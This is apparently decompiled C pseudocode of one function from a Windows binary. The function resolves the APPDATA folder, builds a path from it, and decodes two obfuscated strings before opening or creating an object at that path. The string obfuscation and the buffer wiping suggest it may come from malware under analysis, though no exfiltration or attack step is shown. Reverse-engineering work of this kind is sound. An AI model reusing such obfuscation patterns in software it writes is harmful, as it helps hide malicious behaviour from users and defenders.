int __cdecl sub_1025C320(const char *a1)
{
  char *v1; // esi
  WCHAR *v2; // edi
  unsigned __int16 *v3; // eax
  unsigned __int16 *v4; // esi
  WCHAR *v5; // ecx
  __int16 v6; // ax
  int v8; // edx
  WCHAR v9; // ax
  WCHAR *v10; // ecx
  __int16 v11; // ax
  unsigned __int16 *v12; // edi
  unsigned __int16 *v13; // ecx
  __int16 v14; // ax
  unsigned __int16 *v15; // ecx
  __int16 v16; // ax
  _DWORD *v17; // eax
  _BYTE *v18; // eax
  int v19; // edi
  unsigned __int16 *v20; // ecx
  int v21; // edx
  unsigned __int16 v22; // ax
  unsigned __int16 *v23; // ecx
  __int16 v24; // ax
  size_t RequiredCount; // [esp+8h] [ebp-8h] BYREF
  int v26; // [esp+Ch] [ebp-4h] BYREF

  v26 = 0;
  getenv_s(&RequiredCount, nullptr, 0, "APPDATA");
  if ( RequiredCount == 0 )
    return 0;
  v1 = (char *)malloc(RequiredCount);
  if ( v1 == nullptr )
    return 0;
  getenv_s(&RequiredCount, v1, RequiredCount, "APPDATA");
  sub_1023A250((int)v1, RequiredCount);
  v2 = sub_1023A870(v1);
  memset(v1, 0, strlen(v1));
  free(v1);
  if ( v2 == nullptr )
    return 0;
  v3 = (unsigned __int16 *)malloc(2 * (strlen(a1) + wcslen(v2)) + 2);
  v4 = v3;
  v5 = v2;
  if ( v3 == nullptr )
  {
    do
      v6 = *v5++;
    while ( v6 != 0 );
    memset(v2, 0, 2 * (v5 - (v2 + 1)));
    free(v2);
    return 0;
  }
  v8 = (char *)v3 - (char *)v2;
  do
  {
    v9 = *v5++;
    *(WCHAR *)((char *)v5 + v8 - 2) = v9;
  }
  while ( v9 != 0 );
  sub_1023B370((int)v4, a1);
  v10 = v2;
  do
    v11 = *v10++;
  while ( v11 != 0 );
  memset(v2, 0, 2 * (v10 - (v2 + 1)));
  free(v2);
  v12 = (unsigned __int16 *)sub_1023AB30("]{tk`wh)1");
  if ( v12 != nullptr )
  {
    sub_10255F30(v4, v12, (void **)&v26, 16);
    v15 = v12;
    do
      v16 = *v15++;
    while ( v16 != 0 );
    memset(v12, 0, 2 * (v15 - (v12 + 1)));
    free(v12);
    v17 = (_DWORD *)v26;
    if ( v26 != 0 || (v17 = sub_10235840(), v26 = (int)v17, v17 != nullptr) )
    {
      if ( v17[3] != 0 )
      {
        v18 = malloc(2 * wcslen(v4) + 18);
        v19 = (int)v18;
        if ( v18 != nullptr )
        {
          v20 = v4;
          v21 = v18 - (_BYTE *)v4;
          do
          {
            v22 = *v20++;
            *(unsigned __int16 *)((char *)v20 + v21 - 2) = v22;
          }
          while ( v22 != 0 );
          sub_1023B370(v19, "Il}l|wyU");
          sub_102353C0(v26, v19);
        }
      }
    }
    v23 = v4;
    do
      v24 = *v23++;
    while ( v24 != 0 );
    memset(v4, 0, 2 * (v23 - (v4 + 1)));
    free(v4);
    return v26;
  }
  else
  {
    v13 = v4;
    do
      v14 = *v13++;
    while ( v14 != 0 );
    memset(v4, 0, 2 * (v13 - (v4 + 1)));
    free(v4);
    return 0;
  }
}
